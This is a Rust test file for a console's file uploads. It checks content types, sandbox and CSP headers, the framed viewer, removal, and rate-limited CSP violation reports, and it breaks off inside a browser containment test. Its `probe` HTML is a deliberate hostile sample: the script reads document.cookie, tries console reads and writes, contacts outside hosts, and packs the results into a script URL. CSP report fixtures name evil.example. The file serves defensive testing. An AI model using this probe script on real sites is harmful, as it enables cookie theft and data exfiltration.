//! Files on a post through a socket (console-api.md, Amendment 2026-12-06
//! (12), ticket 43): the owner's upload, a post that carries files, the
//! bytes with the headers ruled for each kind, the viewer, removal, a row
//! whose bytes are gone, and the browser's report of a blocked load.

use super::passkey::enrolled_with;
use super::*;
use crate::store::picture_samples::{gif, jpeg, png, webp_lossy};

const HTML: &[u8] = b"<!doctype html><title>t</title><script>document.title='ran'</script>";

/// `method` to `path` with `body`, `extra` header lines and the session
/// when given: the answer's head and body.
pub(super) fn call(
    world: &World,
    session: Option<&str>,
    method: &str,
    path: &str,
    extra: &str,
    body: &[u8],
) -> (String, Vec<u8>) {
    let cookie = session.map_or(String::new(), |s| format!("Cookie: yard_session={s}\r\n"));
    let mut request = format!(
        "{method} {path} HTTP/1.1\r\nHost: {addr}\r\nOrigin: http://localhost:{port}\r\n\
         {extra}{cookie}Content-Length: {length}\r\n\r\n",
        addr = world.addr,
        port = world.addr.port(),
        length = body.len(),
    )
    .into_bytes();
    request.extend(body);
    let mut stream = TcpStream::connect(world.addr).unwrap();
    stream.write_all(&request).unwrap();
    let mut answer = Vec::new();
    stream.read_to_end(&mut answer).unwrap();
    let at = answer.windows(4).position(|w| w == b"\r\n\r\n").unwrap() + 4;
    (
        String::from_utf8(answer[..at].to_vec()).unwrap(),
        answer[at..].to_vec(),
    )
}

/// Upload `bytes` named `name` (sent percent-encoded): the status and reply.
pub(super) fn upload(world: &World, session: &str, name: &str, bytes: &[u8]) -> (String, Value) {
    let encoded: String = name
        .bytes()
        .map(|b| match b.is_ascii_alphanumeric() || b == b'.' {
            true => (b as char).to_string(),
            false => format!("%{b:02X}"),
        })
        .collect();
    let extra =
        format!("Content-Type: application/octet-stream\r\nX-Yard-File-Name: {encoded}\r\n");
    let (head, body) = call(world, Some(session), "POST", "/api/files", &extra, bytes);
    (
        status(&head).to_string(),
        serde_json::from_slice(&body).unwrap(),
    )
}

pub(super) fn uploaded(world: &World, session: &str, name: &str, bytes: &[u8]) -> i64 {
    let (code, reply) = upload(world, session, name, bytes);
    assert_eq!(code, "200", "{reply}");
    reply["id"].as_i64().unwrap()
}

/// A JSON write in the session: the status and reply.
pub(super) fn write(world: &World, session: &str, path: &str, body: &Value) -> (String, Value) {
    let (head, reply) = call(
        world,
        Some(session),
        "POST",
        path,
        "Content-Type: application/json\r\n",
        body.to_string().as_bytes(),
    );
    (
        status(&head).to_string(),
        serde_json::from_slice(&reply).unwrap(),
    )
}

/// A new thread to `surveyor` carrying `files`: its root's id.
pub(super) fn thread(world: &World, session: &str, files: &[i64]) -> i64 {
    let (code, reply) = write(
        world,
        session,
        "/api/topics",
        &json!({ "text": "look", "to": "surveyor", "files": files }),
    );
    assert_eq!(code, "200", "{reply}");
    reply["topic"].as_i64().unwrap()
}

/// `GET /api/files/{id}` in the session, framed by the viewer or not.
fn fetch(world: &World, session: Option<&str>, id: i64, framed: bool) -> (String, Vec<u8>) {
    let extra = match framed {
        true => "Sec-Fetch-Dest: iframe\r\nSec-Fetch-Site: same-origin\r\n",
        false => "Sec-Fetch-Dest: document\r\nSec-Fetch-Site: none\r\n",
    };
    call(
        world,
        session,
        "GET",
        &format!("/api/files/{id}"),
        extra,
        b"",
    )
}

fn topic(world: &World, session: &str, id: i64) -> Value {
    let (head, body) = call(
        world,
        Some(session),
        "GET",
        &format!("/api/topics/{id}"),
        "",
        b"",
    );
    assert_eq!(status(&head), "200", "{head}");
    serde_json::from_slice(&body).unwrap()
}

pub(super) fn topics_count(world: &World) -> usize {
    let filter = crate::store::PostFilter {
        addressee: "surveyor",
        after: 0,
        kind: None,
        open_questions: false,
    };
    world.store.read_posts(&filter).unwrap().len()
}

/// The subjects of the audit's `action` rows, oldest first.
fn audited(world: &World, action: &str) -> Vec<String> {
    let rows = world.store.audit_rows().unwrap();
    rows.into_iter()
        .filter(|(_, done, _)| done == action)
        .map(|(_, _, subject)| subject)
        .collect()
}

#[test]
fn an_upload_is_stored_by_hash_and_a_bad_one_is_refused() {
    let (world, phone) = enrolled_with("files-upload", false);
    let (code, reply) = upload(&world, &phone.session, "dir/räksmörgås.html", HTML);
    assert_eq!(code, "200", "{reply}");
    assert_eq!(reply["name"], "räksmörgås.html");
    assert_eq!(reply["kind"], "html");
    assert_eq!(reply["size"], HTML.len());
    let row = world
        .store
        .file(reply["id"].as_i64().unwrap())
        .unwrap()
        .unwrap();
    assert!(world.dir.join("files").join(&row.hash).is_file());
    // Not UTF-8, a NUL byte: refused, coded.
    let (code, reply) = upload(&world, &phone.session, "a.txt", &[0xff, 0xfe]);
    assert_eq!((code.as_str(), &reply["error"]), ("400", &json!("kind")));
    let (code, reply) = upload(&world, &phone.session, "a.txt", b"a\0b");
    assert_eq!((code.as_str(), &reply["error"]), ("400", &json!("kind")));
    // Over the size, from its declared length.
    let large = vec![b'a'; 10_000_001];
    let (code, reply) = upload(&world, &phone.session, "a.txt", &large);
    assert_eq!(
        (code.as_str(), &reply["error"]),
        ("413", &json!("size")),
        "{reply}"
    );
    // No name, and no session.
    let (head, _) = call(&world, Some(&phone.session), "POST", "/api/files", "", HTML);
    assert_eq!(status(&head), "400");
    let (head, _) = call(
        &world,
        None,
        "POST",
        "/api/files",
        "X-Yard-File-Name: a.html\r\n",
        HTML,
    );
    assert_eq!(status(&head), "401");
}

#[test]
fn an_upload_says_when_its_sender_gave_it_no_name() {
    let (world, phone) = enrolled_with("files-unnamed", false);
    let unnamed = |target: &str, name: &str| {
        let extra = format!("X-Yard-File-Name: {name}\r\n");
        let image = png(4, 4);
        let s = Some(phone.session.as_str());
        let (head, body) = call(&world, s, "POST", target, &extra, &image);
        assert_eq!(status(&head), "200", "{head}");
        let reply: Value = serde_json::from_slice(&body).unwrap();
        let id = reply["id"].as_i64().unwrap();
        world.store.file(id).unwrap().unwrap().unnamed
    };
    assert!(unnamed("/api/files?unnamed=1", "pasted-1.png"));
    assert!(unnamed("/api/files", ""));
    assert!(!unnamed("/api/files", "pasted-1.png"));
}

#[test]
fn settings_reads_the_space_used_as_the_upload_check_counts_it() {
    let (world, phone) = enrolled_with("files-used", false);
    let s = &phone.session;
    let read = |world: &World| {
        let (head, body) = call(world, Some(s), "GET", "/api/settings", "", &[]);
        assert_eq!(status(&head), "200", "{head}");
        serde_json::from_slice::<Value>(&body).unwrap()
    };
    assert_eq!(read(&world)["files"]["used_bytes"], 0);
    uploaded(&world, s, "page.html", HTML);
    uploaded(&world, s, "shot.png", &png(320, 240));
    // The same bytes again are held once.
    uploaded(&world, s, "again.html", HTML);
    let used = world.store.files_used_bytes().unwrap();
    assert_eq!(used as usize, HTML.len() + png(320, 240).len());
    let value = read(&world);
    assert_eq!(value["files"]["used_bytes"], used);
    // The limit the Files row reads it against is an operating setting (D-324-1).
    let limit = value["operating"]
        .as_array()
        .unwrap()
        .iter()
        .find(|row| row["key"] == "console.files_max_total_bytes")
        .unwrap();
    assert_eq!(limit["value"], world.config.file_limits().max_total);
}

#[test]
fn a_post_takes_up_to_ten_files_and_a_bad_list_refuses_the_whole_post() {
    let (world, phone) = enrolled_with("files-post", false);
    let s = &phone.session;
    let image = uploaded(&world, s, "shot.png", &png(320, 240));
    let page = uploaded(&world, s, "page.html", HTML);
    let root = thread(&world, s, &[image, page]);
    let read = topic(&world, s, root);
    let files = &read["posts"][0]["files"];
    assert_eq!(files[0]["id"], image);
    assert_eq!(files[0]["kind"], "png");
    assert_eq!(
        (files[0]["width"].as_i64(), files[0]["height"].as_i64()),
        (Some(320), Some(240))
    );
    assert_eq!(files[1]["kind"], "html");
    assert_eq!(files[1]["width"], Value::Null);
    assert_eq!(files[1]["removed"], false);
    assert_eq!(files[1]["missing"], false);
    let before = topics_count(&world);
    // A used one, an unknown one, eleven: refused whole, nothing posted.
    let eleven: Vec<i64> = (0..11)
        .map(|n| uploaded(&world, s, &format!("{n}.txt"), format!("{n}").as_bytes()))
        .collect();
    for files in [vec![image], vec![999_999], eleven.clone()] {
        let (code, reply) = write(
            &world,
            s,
            "/api/topics",
            &json!({ "text": "again", "to": "surveyor", "files": files }),
        );
        assert_eq!(
            (code.as_str(), &reply["error"]),
            ("400", &json!("files")),
            "{reply}"
        );
        let (code, reply) = write(
            &world,
            s,
            &format!("/api/topics/{root}/reply"),
            &json!({ "text": "again", "files": files }),
        );
        assert_eq!(
            (code.as_str(), &reply["error"]),
            ("400", &json!("files")),
            "{reply}"
        );
    }
    assert_eq!(topics_count(&world), before);
    // A reply takes ten.
    let (code, reply) = write(
        &world,
        s,
        &format!("/api/topics/{root}/reply"),
        &json!({ "text": "ten", "files": eleven[..10] }),
    );
    assert_eq!(code, "200", "{reply}");
    let read = topic(&world, s, root);
    assert_eq!(read["posts"][1]["files"].as_array().unwrap().len(), 10);
    // Files alone make a reply (D-319-1, 1); nothing at all is still refused.
    let (code, reply) = write(
        &world,
        s,
        &format!("/api/topics/{root}/reply"),
        &json!({ "text": "", "files": [eleven[10]] }),
    );
    assert_eq!(code, "200", "{reply}");
    let read = topic(&world, s, root);
    assert_eq!(read["posts"][2]["files"][0]["id"], eleven[10]);
    let (code, _) = write(
        &world,
        s,
        &format!("/api/topics/{root}/reply"),
        &json!({ "text": " ", "files": [] }),
    );
    assert_eq!(code, "400");
}

#[test]
fn an_image_signature_with_no_image_header_is_a_sealed_download() {
    let (world, phone) = enrolled_with("files-octet", false);
    let s = &phone.session;
    let junk = uploaded(&world, s, "a.png", b"\x89PNG\r\n\x1a\nnot a png");
    thread(&world, s, &[junk]);
    for framed in [false, true] {
        let (head, body) = fetch(&world, Some(s), junk, framed);
        assert_eq!(status(&head), "200", "{head}");
        assert_eq!(
            header(&head, "content-type"),
            Some("application/octet-stream")
        );
        assert!(
            header(&head, "content-disposition")
                .unwrap()
                .starts_with("attachment; filename=\"a.png\""),
            "{head}"
        );
        assert_eq!(
            header(&head, "content-security-policy"),
            Some("default-src 'none'; sandbox")
        );
        assert_eq!(header(&head, "x-content-type-options"), Some("nosniff"));
        assert_eq!(body, b"\x89PNG\r\n\x1a\nnot a png");
    }
}

#[test]
fn each_kind_is_served_with_its_headers_and_a_text_kind_only_framed() {
    let (world, phone) = enrolled_with("files-get", false);
    let s = &phone.session;
    let image_named_html = uploaded(&world, s, "a.html", &png(64, 64));
    let html_named_png = uploaded(&world, s, "a.png", HTML);
    let pdf = uploaded(&world, s, "r.pdf", b"%PDF-1.7\n%%EOF\n");
    let html = uploaded(&world, s, "räk.html", HTML);
    let svg = uploaded(
        &world,
        s,
        "d.svg",
        b"<svg xmlns='http://www.w3.org/2000/svg'/>",
    );
    let csv = uploaded(&world, s, "d.csv", b"a,b\n1,2\n");
    let markdown = uploaded(&world, s, "n.md", b"# n\n");
    let json = uploaded(&world, s, "d.json", b"{\"a\":1}");
    let jpeg_file = uploaded(&world, s, "p.jpg", &jpeg(8, 8));
    let webp_file = uploaded(&world, s, "p.webp", &webp_lossy(8, 8));
    let gif_file = uploaded(&world, s, "p.gif", &gif());
    thread(
        &world,
        s,
        &[
            image_named_html,
            html_named_png,
            pdf,
            html,
            svg,
            csv,
            markdown,
            json,
            jpeg_file,
        ],
    );
    thread(&world, s, &[webp_file, gif_file]);

    // Every image kind: its own type, inline, under the image policy.
    for (id, mime, name) in [
        (jpeg_file, "image/jpeg", "p.jpg"),
        (webp_file, "image/webp", "p.webp"),
        (gif_file, "image/gif", "p.gif"),
    ] {
        let (head, _) = fetch(&world, Some(s), id, false);
        assert_eq!(status(&head), "200", "{head}");
        assert_eq!(header(&head, "content-type"), Some(mime));
        assert_eq!(
            header(&head, "content-disposition"),
            Some(format!("inline; filename=\"{name}\"; filename*=UTF-8''{name}").as_str())
        );
        assert_eq!(
            header(&head, "content-security-policy"),
            Some("default-src 'none'; sandbox")
        );
        assert_eq!(header(&head, "x-content-type-options"), Some("nosniff"));
        assert_eq!(header(&head, "cache-control"), Some("private, immutable"));
    }

    let (head, body) = fetch(&world, Some(s), image_named_html, false);
    assert_eq!(status(&head), "200", "{head}");
    assert_eq!(header(&head, "content-type"), Some("image/png"));
    assert_eq!(
        header(&head, "content-disposition"),
        Some("inline; filename=\"a.html\"; filename*=UTF-8''a.html")
    );
    assert_eq!(
        header(&head, "content-security-policy"),
        Some("default-src 'none'; sandbox")
    );
    assert_eq!(header(&head, "x-content-type-options"), Some("nosniff"));
    assert_eq!(header(&head, "cache-control"), Some("private, immutable"));
    assert_eq!(body, png(64, 64));

    let (head, _) = fetch(&world, Some(s), pdf, false);
    assert_eq!(header(&head, "content-type"), Some("application/pdf"));
    assert!(
        header(&head, "content-disposition")
            .unwrap()
            .starts_with("attachment; filename=\"r.pdf\"")
    );
    assert_eq!(
        header(&head, "content-security-policy"),
        Some("default-src 'none'; sandbox")
    );

    let text_csp = "sandbox allow-scripts; default-src 'none'; \
        script-src 'unsafe-inline' https://cdnjs.cloudflare.com; \
        style-src 'unsafe-inline' https://cdnjs.cloudflare.com; img-src data:; \
        font-src data: https://cdnjs.cloudflare.com; report-uri /api/files/blocked";
    for (id, mime) in [
        (html, "text/html"),
        (svg, "image/svg+xml"),
        (csv, "text/plain; charset=utf-8"),
        (markdown, "text/plain; charset=utf-8"),
        (json, "text/plain; charset=utf-8"),
        // HTML named a.png is never served as an image.
        (html_named_png, "text/plain; charset=utf-8"),
    ] {
        let (head, _) = fetch(&world, Some(s), id, true);
        assert_eq!(status(&head), "200", "{head}");
        assert_eq!(header(&head, "content-type"), Some(mime));
        assert_eq!(header(&head, "content-security-policy"), Some(text_csp));
        assert_eq!(header(&head, "x-frame-options"), Some("SAMEORIGIN"));
        assert_eq!(header(&head, "x-content-type-options"), Some("nosniff"));
        assert_eq!(header(&head, "cache-control"), Some("private, immutable"));
        assert!(
            header(&head, "content-disposition")
                .unwrap()
                .starts_with("inline; filename=")
        );
        // Asked for outside the viewer's frame: sent to the viewer.
        let (head, _) = fetch(&world, Some(s), id, false);
        assert_eq!(status(&head), "303", "{head}");
        let viewer = format!("/files/{id}");
        assert_eq!(header(&head, "location"), Some(viewer.as_str()));
    }
    let (head, _) = fetch(&world, Some(s), html, true);
    assert_eq!(
        header(&head, "content-disposition"),
        Some("inline; filename=\"r_k.html\"; filename*=UTF-8''r%C3%A4k.html")
    );
    // A session only.
    let (head, _) = fetch(&world, None, html, true);
    assert_eq!(status(&head), "401");
    let (head, _) = fetch(&world, Some("not-a-session"), image_named_html, false);
    assert_eq!(status(&head), "401");
    let (head, _) = fetch(&world, Some(s), 999_999, true);
    assert_eq!(status(&head), "404");
}

/// `GET /api/files/{id}/text` with `head` as its credential line: the
/// answer's head and JSON.
fn text_of(world: &World, head: &str, id: i64) -> (String, Value) {
    let path = format!("/api/files/{id}/text");
    let (head, body) = call(world, None, "GET", &path, head, b"");
    (head, serde_json::from_slice(&body).unwrap())
}

#[test]
fn a_text_file_is_read_as_json_and_other_kinds_are_refused() {
    let (world, phone) = enrolled_with("files-text", false);
    let s = &phone.session;
    let cookie = format!("Cookie: yard_session={s}\r\n");
    let readable: [(&str, &str, &str); 4] = [
        ("räk.md", "markdown", "# räk\n<script>x()</script>\n"),
        ("notes.log", "text", "one\ntwo\n"),
        ("t.csv", "csv", "a,b\n1,\"2\"\n"),
        ("t.json", "json", "{\"a\": 1}\n"),
    ];
    let ids: Vec<i64> = readable
        .iter()
        .map(|(name, _, text)| uploaded(&world, s, name, text.as_bytes()))
        .collect();
    let others = [
        uploaded(&world, s, "a.html", HTML),
        uploaded(
            &world,
            s,
            "a.svg",
            b"<svg xmlns='http://www.w3.org/2000/svg'/>",
        ),
        uploaded(&world, s, "a.png", &png(2, 2)),
        uploaded(&world, s, "a.pdf", b"%PDF-1.7\n"),
    ];
    thread(&world, s, &[ids.as_slice(), &others].concat());

    for (id, (name, kind, text)) in ids.iter().zip(readable) {
        let (head, value) = text_of(&world, &cookie, *id);
        assert_eq!(status(&head), "200", "{head}");
        assert_eq!(header(&head, "content-type"), Some("application/json"));
        assert_eq!(header(&head, "x-content-type-options"), Some("nosniff"));
        assert_eq!(header(&head, "cache-control"), Some("no-store"));
        assert_eq!(
            value,
            json!({ "id": id, "name": name, "kind": kind, "text": text })
        );
    }
    for id in others {
        let (head, value) = text_of(&world, &cookie, id);
        assert_eq!(status(&head), "404", "{head}");
        assert_eq!(value["error"], "kind", "{value}");
    }

    let (head, value) = text_of(&world, "", ids[0]);
    assert_eq!(
        (status(&head), &value["error"]),
        ("401", &json!("sign_in")),
        "{value}"
    );
    let token = "yard_worker_testtokenfortextread";
    let worker = crate::store::NewToken {
        identity: "worker:box".to_string(),
        hash: crate::service::actor::hash(token),
        scope: json!({}),
        bind_uid: None,
        ticket: None,
        claim_gen: None,
        expires_at: Some(Timestamp(i64::MAX)),
    };
    world.store.issue_token(&worker, "owner").unwrap();
    let (head, value) = text_of(
        &world,
        &format!("Authorization: Bearer {token}\r\n"),
        ids[0],
    );
    assert_eq!(
        (status(&head), &value["error"]),
        ("403", &json!("forbidden")),
        "{value}"
    );

    // Removed, and bytes gone: 404 as the bytes' read answers them.
    let path = format!("/api/files/{}", ids[0]);
    let (head, _) = call(&world, Some(s), "DELETE", &path, "", b"");
    assert_eq!(status(&head), "200", "{head}");
    let hash = world.store.file(ids[1]).unwrap().unwrap().hash;
    std::fs::remove_file(world.dir.join("files").join(hash)).unwrap();
    for id in [ids[0], ids[1], 999_999] {
        let (head, value) = text_of(&world, &cookie, id);
        assert_eq!(status(&head), "404", "{head}");
        assert_eq!(value["error"], "Not Found", "{value}");
    }
}

#[test]
fn the_viewer_frames_a_text_kind_and_sends_a_pdf_to_its_download() {
    let (world, phone) = enrolled_with("files-viewer", false);
    let s = &phone.session;
    let html = uploaded(&world, s, "<b>.html", HTML);
    let pdf = uploaded(&world, s, "r.pdf", b"%PDF-1.7\n");
    thread(&world, s, &[html, pdf]);
    let (head, body) = call(&world, Some(s), "GET", &format!("/files/{html}"), "", b"");
    let body = String::from_utf8(body).unwrap();
    assert_eq!(status(&head), "200", "{head}");
    assert_eq!(
        header(&head, "content-security-policy"),
        Some("default-src 'none'; style-src 'unsafe-inline'; frame-src 'self'")
    );
    assert!(
        body.contains(&format!(
            "<iframe sandbox=\"allow-scripts\" src=\"/api/files/{html}\""
        )),
        "{body}"
    );
    assert!(
        body.contains("&lt;b&gt;.html") && !body.contains("<b>"),
        "{body}"
    );
    let (_, body) = call(&world, Some(s), "GET", &format!("/files/{pdf}"), "", b"");
    let body = String::from_utf8(body).unwrap();
    assert!(
        body.contains(&format!("content=\"0;url=/api/files/{pdf}\"")),
        "{body}"
    );
    assert!(!body.contains("<iframe"));
    // With no session the viewer signs in first: its own script, nothing framed.
    let (head, body) = call(&world, None, "GET", &format!("/files/{html}"), "", b"");
    let body = String::from_utf8(body).unwrap();
    assert_eq!(status(&head), "401");
    assert_eq!(
        header(&head, "content-security-policy"),
        Some(
            "default-src 'none'; script-src 'self'; connect-src 'self'; style-src 'unsafe-inline'"
        )
    );
    assert!(
        body.contains("<script src=\"/viewer.js\"></script>"),
        "{body}"
    );
    assert!(
        body.contains("id=\"signin\"") && !body.contains("<iframe"),
        "{body}"
    );
    let (head, body) = call(&world, None, "GET", "/viewer.js", "", b"");
    assert_eq!(status(&head), "200", "{head}");
    assert!(
        String::from_utf8(body)
            .unwrap()
            .contains("/auth/login/options")
    );
}

#[test]
fn removing_stops_serving_and_keeps_the_bytes_and_gone_bytes_read_missing() {
    let (world, phone) = enrolled_with("files-remove", false);
    let s = &phone.session;
    let kept = uploaded(&world, s, "a.png", &png(64, 64));
    let gone = uploaded(&world, s, "b.md", b"# b");
    let root = thread(&world, s, &[kept, gone]);
    let (head, body) = call(
        &world,
        Some(s),
        "DELETE",
        &format!("/api/files/{kept}"),
        "",
        b"",
    );
    assert_eq!(status(&head), "200", "{}", String::from_utf8_lossy(&body));
    let (head, _) = fetch(&world, Some(s), kept, false);
    assert_eq!(status(&head), "404");
    let hash = world.store.file(kept).unwrap().unwrap().hash;
    assert!(world.dir.join("files").join(&hash).is_file());
    assert_eq!(audited(&world, "file.removed").len(), 1);
    // The bytes of a row gone: it reads missing and serves 404, not 500.
    let hash = world.store.file(gone).unwrap().unwrap().hash;
    std::fs::remove_file(world.dir.join("files").join(hash)).unwrap();
    let (head, _) = fetch(&world, Some(s), gone, true);
    assert_eq!(status(&head), "404");
    let read = topic(&world, s, root);
    let files = &read["posts"][0]["files"];
    assert_eq!(
        (&files[0]["removed"], &files[0]["missing"]),
        (&json!(true), &json!(false))
    );
    assert_eq!(
        (&files[1]["removed"], &files[1]["missing"]),
        (&json!(false), &json!(true))
    );
}

#[test]
fn a_blocked_load_is_taken_without_origin_or_session_once_a_minute_for_a_file() {
    let (world, phone) = enrolled_with("files-blocked", false);
    let file = uploaded(&world, &phone.session, "a.html", HTML);
    thread(&world, &phone.session, &[file]);
    let report = |blocked: &str| {
        json!({ "csp-report": {
            "document-uri": format!("http://localhost:{}/api/files/{file}", world.addr.port()),
            "blocked-uri": blocked,
            "violated-directive": "script-src-elem",
        } })
        .to_string()
    };
    let post = |body: &str| {
        let request = format!(
            "POST /api/files/blocked HTTP/1.1\r\nContent-Type: application/csp-report\r\n\
             Content-Length: {}\r\n\r\n{body}",
            body.len()
        );
        send(world.addr, request.as_bytes())
    };
    let blocked = || audited(&world, "file.blocked");
    let answer = post(&report("https://evil.example/x.js"));
    assert_eq!(status(&answer), "200", "{answer}");
    assert_eq!(
        blocked(),
        vec![json!({ "file": file, "host": "evil.example" }).to_string()]
    );
    // Within the minute: taken, not written.
    assert_eq!(status(&post(&report("https://other.example/y.js"))), "200");
    assert_eq!(blocked().len(), 1);
    world.clock.advance(Duration::from_secs(61));
    assert_eq!(status(&post(&report("https://other.example/y.js"))), "200");
    assert_eq!(blocked().len(), 2);
    // Over 4 KB, or not a report.
    let large = report(&format!("https://evil.example/{}", "a".repeat(4096)));
    assert_eq!(status(&post(&large)), "413");
    assert_eq!(status(&post("{not json")), "400");
    assert_eq!(status(&post(&report("inline"))), "400");
    // An address that is not whole: a port that is no number.
    assert_eq!(
        status(&post(&report("https://evil.example:invalid/x"))),
        "400"
    );
    assert_eq!(blocked().len(), 2);
}

/// A page's blocked loads are reported together, each on its own
/// connection, so the console stores them in no fixed order: whichever comes
/// first is the file's one row for the minute, and it names a host the page
/// posted (t-479).
#[test]
fn reports_for_one_file_at_once_keep_one_row_naming_a_reported_host() {
    let (world, phone) = enrolled_with("files-blocked-race", false);
    let file = uploaded(&world, &phone.session, "a.html", HTML);
    thread(&world, &phone.session, &[file]);
    let hosts = [
        "far.example",
        "far.example",
        "far.example",
        "127.0.0.1",
        "127.0.0.1",
    ];
    let document = format!("http://localhost:{}/api/files/{file}", world.addr.port());
    let addr = world.addr;
    let posts: Vec<_> = hosts
        .iter()
        .map(|host| {
            let body = json!({ "csp-report": {
                "document-uri": document,
                "blocked-uri": format!("http://{host}/x"),
                "violated-directive": "connect-src",
            } })
            .to_string();
            std::thread::spawn(move || {
                let request = format!(
                    "POST /api/files/blocked HTTP/1.1\r\nContent-Type: application/csp-report\r\n\
                     Content-Length: {}\r\n\r\n{body}",
                    body.len()
                );
                send(addr, request.as_bytes())
            })
        })
        .collect();
    for post in posts {
        let answer = post.join().unwrap();
        assert_eq!(status(&answer), "200", "{answer}");
    }
    let blocked = audited(&world, crate::store::FILE_BLOCKED);
    assert_eq!(blocked.len(), 1, "one row a minute for a file: {blocked:?}");
    let row: Value = serde_json::from_str(&blocked[0]).unwrap();
    assert_eq!(row["file"], json!(file));
    assert!(
        hosts.contains(&row["host"].as_str().unwrap_or_default()),
        "{row}"
    );
}

/// An HTML file that probes what it may do, then leaves by `leave`.
fn probe(leave: &str) -> Vec<u8> {
    format!(
        r#"<!doctype html><meta charset="utf-8"><body>
<script src="https://cdnjs.cloudflare.com/listed.js"></script>
<script src="http://far.example/script.js"></script>
<img src="http://far.example/img.png">
<a id="link" href="http://far.example/link">far</a>
<form id="far" action="http://far.example/form" method="post"><input name="a" value="b"></form>
<form id="write" action="/api/topics" method="post"><input name="text" value="x"></form>
<script>
const r = {{ ran: true, listed: typeof listedLoaded !== "undefined" }};
try {{ r.cookie = document.cookie; }} catch (e) {{ r.cookie = "refused " + e.name; }}
fetch("http://far.example/fetch").then(() => "reached", () => "refused").then(far => Promise.all([
  fetch("/api/topics").then(x => x.text()).then(t => "read " + t.length, () => "refused"),
  fetch("/api/topics", {{ method: "POST", headers: {{ "content-type": "application/json" }},
    body: JSON.stringify({{ text: "from a file", to: "surveyor" }}) }}).then(x => "wrote " + x.status, () => "refused"),
]).then(([read, write]) => [read, write, far])).then(([read, write, far]) => {{
  Object.assign(r, {{ read, write, far }});
  try {{ r.open = window.open("http://far.example/open") ? "opened" : "refused"; }} catch (e) {{ r.open = "refused"; }}
  const s = document.createElement("script");
  s.src = "https://cdnjs.cloudflare.com/report.js?" + encodeURIComponent(JSON.stringify(r));
  s.onload = s.onerror = () => {{
    try {{ document.getElementById("far").submit(); }} catch (e) {{}}
    try {{ document.getElementById("write").submit(); }} catch (e) {{}}
    {leave}
    // The attempts are made: tell the harness, from the listed host.
    const done = document.createElement("script");
    done.src = "https://cdnjs.cloudflare.com/attempted.js";
    document.body.appendChild(done);
  }};
  document.body.appendChild(s);
}});
</script>"#
    )
    .into_bytes()
}

/// Where a tool was found, or what was looked for.
type Found = Result<PathBuf, String>;

/// The browsers the viewer's containment is tested in, each with where it
/// was found: full Chrome and chrome-headless-shell, which carry out the
/// viewer's policy each in their own way (t-402), and `node`, which drives
/// them. A local check runs with a cleared environment, so `PATH` may miss
/// where they are installed: each is looked for where its variable
/// (`CHROME`, `CHROME_HEADLESS_SHELL`, `NODE`) names it, then on `PATH`,
/// then in the usual install places. An error names what is missing and
/// where it was looked for.
pub(super) fn browser_tools() -> ([(&'static str, Found); 2], Found) {
    let home = crate::testing::opt_in("HOME").map(PathBuf::from);
    let chrome = find_tool(
        "CHROME",
        &[
            "google-chrome",
            "google-chrome-stable",
            "chromium",
            "chromium-browser",
        ],
        &[
            "/Applications/Google Chrome.app/Contents/MacOS/Google Chrome",
            "~/Applications/Google Chrome.app/Contents/MacOS/Google Chrome",
            "/Applications/Chromium.app/Contents/MacOS/Chromium",
            "~/Applications/Chromium.app/Contents/MacOS/Chromium",
            "/usr/bin/google-chrome",
            "/usr/bin/chromium",
            "/usr/bin/chromium-browser",
        ],
        home.as_deref(),
    );
    // Puppeteer keeps each shell it installs under
    // `~/.cache/puppeteer/chrome-headless-shell/<platform>-<version>/<dir>/`.
    let cache = home
        .as_deref()
        .map(|home| home.join(".cache/puppeteer/chrome-headless-shell"));
    let cached: Vec<String> = cache
        .iter()
        .flat_map(|dir| std::fs::read_dir(dir).into_iter().flatten().flatten())
        .flat_map(|version| {
            std::fs::read_dir(version.path())
                .into_iter()
                .flatten()
                .flatten()
        })
        .filter_map(|dir| {
            dir.path()
                .join("chrome-headless-shell")
                .to_str()
                .map(str::to_string)
        })
        .collect();
    let shell = find_tool(
        "CHROME_HEADLESS_SHELL",
        &["chrome-headless-shell"],
        &cached.iter().map(String::as_str).collect::<Vec<_>>(),
        home.as_deref(),
    );
    let node = find_tool(
        "NODE",
        &["node"],
        &[
            "/opt/homebrew/bin/node",
            "/usr/local/bin/node",
            "/usr/bin/node",
        ],
        home.as_deref(),
    );
    ([("Chrome", chrome), ("chrome-headless-shell", shell)], node)
}

/// Whether `path` is a regular file the process may run.
fn is_executable(path: &Path) -> bool {
    use std::os::unix::fs::PermissionsExt;
    path.metadata()
        .is_ok_and(|meta| meta.is_file() && meta.permissions().mode() & 0o111 != 0)
}

/// The first executable of: the file `var` names, a file called one of `names` on
/// `PATH`, one of `places` (a leading `~/` is `home`).
fn find_tool(
    var: &str,
    names: &[&str],
    places: &[&str],
    home: Option<&Path>,
) -> Result<PathBuf, String> {
    let named = crate::testing::opt_in(var)
        .filter(|v| !v.is_empty())
        .map(PathBuf::from);
    let path = crate::testing::opt_in("PATH").unwrap_or_default();
    let on_path =
        std::env::split_paths(&path).flat_map(|dir| names.iter().map(move |name| dir.join(name)));
    let usual = places
        .iter()
        .filter_map(|place| match place.strip_prefix("~/") {
            Some(rest) => home.map(|home| home.join(rest)),
            None => Some(PathBuf::from(place)),
        });
    named
        .into_iter()
        .chain(on_path)
        .chain(usual)
        // The path goes to node as an argument, which only carries UTF-8.
        .find(|candidate| candidate.to_str().is_some() && is_executable(candidate))
        .ok_or_else(|| {
            let usual = match places {
                [] => String::new(),
                _ => format!(" or in {}", places.join(", ")),
            };
            format!(
                "no {} (set {var}, or put it on PATH{usual})",
                names.first().unwrap_or(&var),
            )
        })
}

/// The browser test the amendment asks for: an HTML file's script runs in
/// the viewer, reads no console cookie, reads nothing of the console and
/// writes nothing, loads a script from a listed host, and reaches no
/// unlisted host by script, fetch, image, form, new window, link, or the
/// frame's or the top window's address; its blocked loads are reported.
/// It runs in each browser [`browser_tools`] finds, full Chrome and
/// chrome-headless-shell (t-402). A browser or `node` that is missing is
/// skipped with a line naming it; `YARD_REQUIRE_BROWSERS=1`, which CI sets,
/// makes a missing one fail the test instead.
#[test]
fn an_html_file_runs_in_the_viewer_and_reaches_nothing() {
    use std::io::Write;
    let name = "an_html_file_runs_in_the_viewer_and_reaches_nothing";
    let required = crate::testing::opt_in("YARD_REQUIRE_BROWSERS").is_some_and(|v| v == "1");
    let (browsers, node) = browser_tools();
    for (browser, chrome) in browsers {
        match (chrome, &node) {
            (Ok(chrome), Ok(node)) => {
                eprintln!("{name}: in {browser}, {}", chrome.display());
                reaches_nothing_in(browser, &chrome, node);
            }
            (chrome, node) => {
                let missing = [chrome.err(), node.clone().err()]
                    .into_iter()
                    .flatten()
                    .collect::<Vec<_>>()
                    .join("; ");
                assert!(
                    !required,
